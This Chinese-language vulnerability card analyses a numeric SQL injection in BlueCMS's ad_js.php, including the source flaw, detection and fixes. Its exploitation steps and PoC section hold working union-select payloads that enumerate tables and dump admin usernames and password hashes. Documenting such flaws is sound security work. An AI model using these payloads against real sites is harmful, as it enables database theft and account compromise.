---
id: web-generic-sqli-bluecms-adjs-ad-id-union-injection
title: BlueCMS ad_js.php ad_id 未加引号直接拼接：trim+addslashes 形同虚设的数字型联合注入
type: scenario
domain: web
path: web/generic/sqli
technique: unquoted-numeric-sqli-addslashes-bypass-union
aliases:
- BlueCMS SQL注入
- ad_js.php 注入
- blue_ad 联合注入
- BlueCMS ad_id 注入
- 数字型注入 addslashes 无效
tags:
- sqli
- php
- mysql
- union
- error-based
- cms
- source-audit
- bluecms
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V816
  verified_at: '2026-11-15T12:20:17+08:00'
  notes: 已对照原文全文与本地55张图片核对：ad_js.php 源码 trim 后无引号拼接、order by 7/8 字段数、document.write 第7位回显、blue_user 拖库截图与卡一致；未执行命令。原文未写 CMS 受影响版本，未设 affected_versions；dedup 推荐 new，dup-scan 无本卡 pair。
---

## 一句话结论

BlueCMS 前台 `ad_js.php` 把 `$_GET['ad_id']` 仅做 `trim()` 后直接拼进 `WHERE ad_id =` 之后（无引号、无 `intval`），`common.inc.php` 的 `deep_addslashes()` 只能转义引号/反斜杠，对数字上下文完全无效，可用 `-1 union select ...` 联合查询读出整库，且第 7 列会回显进 `document.write`。

## 原理

- 源码形态（ad_js.php）：`$ad_id = !empty($_GET['ad_id']) ? trim($_GET['ad_id']) : '';` 之后执行 `$ad = $db->getone("SELECT * FROM ".table('ad')." WHERE ad_id =".$ad_id);`。`ad_id` 位于 `=` 后的数字上下文，没有单/双引号包裹。
- 全局过滤（include/common.inc.php）：`if(!get_magic_quotes_gpc()){ $_POST=$_POST=deep_addslashes(...); $_GET=deep_addslashes($_GET); ... }`，`deep_addslashes()` 内部就是 `addslashes()`，只转义单引号、双引号、反斜杠和 NUL。数字型注入不需要引号，所以这层过滤对 `-1 union select ...`、` and ...` 完全无效。
- PHP 5.4+ 中 `get_magic_quotes_gpc()` 恒返回 false，`!false === true`，因此过滤分支总是执行——即便如此也挡不住无引号注入。
- 回显链：`getone()` 取回整行后，`$ad['content']` 被 `str_replace` 处理并 `echo "<!--\r\ndocument.write(\"".$ad_content."\");..."` 输出，联合查询的第 7 列正好落在 `document.write` 的字符串里，页面源码中可见查询结果；直接访问 `ad_js.php` 并查看源代码即可读取。
- 报错回显：数据库封装在查询失败时输出 `Error: Query error:<完整 SQL>`（原文截图可见 `SELECT * FROM blue_ad WHERE ad_id =-1 order by 8`），可用于 `order by` 判断字段数。
- 可复用点：这是典型的「后台 CMS 对数字参数只 trim 不 intval」形态；`addslashes`/`magic_quotes` 一类过滤只针对字符串上下文，判断注入时应先看参数两侧有没有引号。

## 触发条件

- 目标为 BlueCMS（源码可获取的经典地方门户 CMS），`ad_js.php` 可直接访问，无登录要求。
- `ad_id` 为空时脚本直接 `exit`，因此 payload 需非空并以数字/负号开头。
- 数据库错误回显未关闭（判断字段数、报错注入时依赖）；联合查询回显依赖 `ad` 表存在且第 7 列为 `content` 字段（BlueCMS 默认结构）。

## 利用步骤

1. 确认回显与字段数：`ad_id=-1 order by 7` 正常、`ad_id=-1 order by 8` 报错，说明查询列数为 7。
2. 联合查询确认回显位：`ad_id=-1 union select 1,2,3,4,5,6,7`，查看页面源码中的 `document.write("...")`，第 7 位回显。
3. 依次读库、读表、读列、读数据：
   - 库：`-1 union select 1,2,3,4,5,6,database()`
   - 表：`-1 union select 1,2,3,4,5,6,(select group_concat(table_name) from information_schema.tables where table_schema=database())`
   - 列：`... where table_name=0x626c75655f75736572`（`blue_user` 的十六进制）绕过引号
   - 数据：`... (select group_concat(user_id,0x7e,user_name,0x7e,pwd) from blue_user)`，即可拿到管理员账号与 MD5 口令哈希。
4. 若 `table_schema=database()` 因引号过滤/编码问题失败，把库名转十六进制（如 `root` → `0x726f6f74`）直接比较，不引入引号。

## PoC

```http
GET /ad_js.php?ad_id=-1%20union%20select%201,2,3,4,5,6,database() HTTP/1.1
Host: target
```

```http
GET /ad_js.php?ad_id=-1%20union%20select%201,2,3,4,5,6,(select%20group_concat(table_name)%20from%20information_schema.tables%20where%20table_schema=0x726f6f74) HTTP/1.1
Host: target
```

```text
# 响应源码（节选）
<!--
document.write("blue_ad,blue_ad_phone,blue_admin,...,blue_user,...");
-->
```

## 变体与关联

- 变体：同参数同样可打反射型 XSS——把 `<script>` 放进 `ad_id` 后 SQL 报错页会原样回显完整查询语句，见 [[web-generic-xss-sql-error-message-query-reflection]]。
- 变体：BlueCMS 其它文件（ann.php、comment.php、user.php 部分参数）也有无引号拼接，但入口处用了 `intval()`，本场景只保留真正可注入的 `ad_id`。
- 关联：[[web-generic-sqli-beescms-admin-multi-point-numeric-delete-parent-injection]] 是同一类「数字型参数未 intval、addslashes 无效」的后台注入形态；通用 SQL 注入绕过思路见 `web/generic/sqli` 目录。
- 边界：参数被 `intval()`/`(int)` 强转、`preg_match('/^\d+$/')` 白名单或参数化查询时失效；`ad_id` 被引号包裹时需改用字符串逃逸思路。

## 检测与防御

- 检测：`ad_js.php` 的 `ad_id` 出现空格、`union`、`order by`、`select`、逗号、十六进制串、注释符；同一 IP 短时间内大量 `order by N` 递增请求；数据库错误页暴露完整 SQL。
- 修复：`$ad_id = intval($_GET['ad_id']);` 或使用参数化查询/PDO 预处理；不要依赖 `addslashes` 处理数字参数。
- 加固：关闭 `display_errors` 与数据库错误回显（错误页只返回通用信息）；对 `ad_id` 做正整数白名单校验；WAF 对 `union select`、`information_schema` 等特征拦截只能作为补充。
